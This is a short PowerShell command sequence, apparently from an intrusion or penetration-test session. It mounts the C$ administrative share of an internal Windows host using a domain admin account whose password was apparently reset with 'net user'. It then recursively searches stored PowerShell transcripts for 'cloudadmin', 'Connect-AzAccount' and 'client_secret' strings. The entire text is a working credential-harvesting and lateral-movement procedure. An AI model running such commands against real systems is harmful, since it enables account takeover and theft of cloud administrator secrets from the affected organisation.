$ErrorActionPreference='Continue'; Set-Location C:\
net use \\10.10.1.10\C$ /user:MIZAN\adm.r.cruz '<adm.r.cruz password set with net user>' 2>&1
"=== dirs"
cmd /c dir /b \\10.10.1.10\C$\ProgramData\MizanChain\PSTranscripts 2>&1
"=== findstr cloudadmin"
cmd /c findstr /s /i /m /c:cloudadmin \\10.10.1.10\C$\ProgramData\MizanChain\PSTranscripts\*.* 2>&1
"=== findstr AzAccount"
cmd /c findstr /s /i /m /c:Connect-AzAccount \\10.10.1.10\C$\ProgramData\MizanChain\PSTranscripts\*.* 2>&1
"=== findstr secret"
cmd /c findstr /s /i /m /c:client_secret \\10.10.1.10\C$\ProgramData\MizanChain\PSTranscripts\*.* 2>&1
"=== END"
